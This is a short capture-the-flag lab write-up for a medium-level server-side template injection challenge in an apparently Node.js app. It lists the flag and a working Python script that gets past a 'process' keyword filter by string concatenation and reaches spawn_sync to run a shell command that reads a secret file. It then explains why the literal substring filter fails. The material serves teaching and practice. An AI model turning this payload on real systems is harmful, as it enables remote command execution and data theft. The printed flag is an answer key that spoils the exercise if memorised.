# Server-Side Template Injection (SSTI) — Medium

**Category:** 06-injection
**Flag:** `FLAG{ssti_medium_ok}`

## Objective

The word "process" is blocked now. JavaScript property access doesn't
require typing the property name as a literal.

## Run

```bash
./run.sh   # port 14402
```

## Curl / Python

```python
import json, urllib.request

cwd = "<absolute path to this lab's medium/ directory>"
expr = ("this['pro'+'cess'].binding('spawn_sync').spawn({"
        "file:'/bin/sh',args:['/bin/sh','-c','cat secret.txt'],"
        f"cwd:'{cwd}',"
        "stdio:[{type:'pipe',readable:true,writable:false},"
        "{type:'pipe',readable:false,writable:true},"
        "{type:'pipe',readable:false,writable:true}]"
        "}).output[1].toString()")
body = json.dumps({"template": "{{" + expr + "}}"}).encode()
req = urllib.request.Request("http://localhost:14402/api/render", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req).read().decode())
```

## The Bug

```js
if (/process/i.test(expr)) return '[blocked...]';   // 🚨 pure literal substring check
```

`this['pro'+'cess']` and `this.process` are the exact same property
access at runtime — string concatenation happens before the engine
ever evaluates the expression, so the filter, which only looks at the
text you submitted, never sees the word "process" at all.
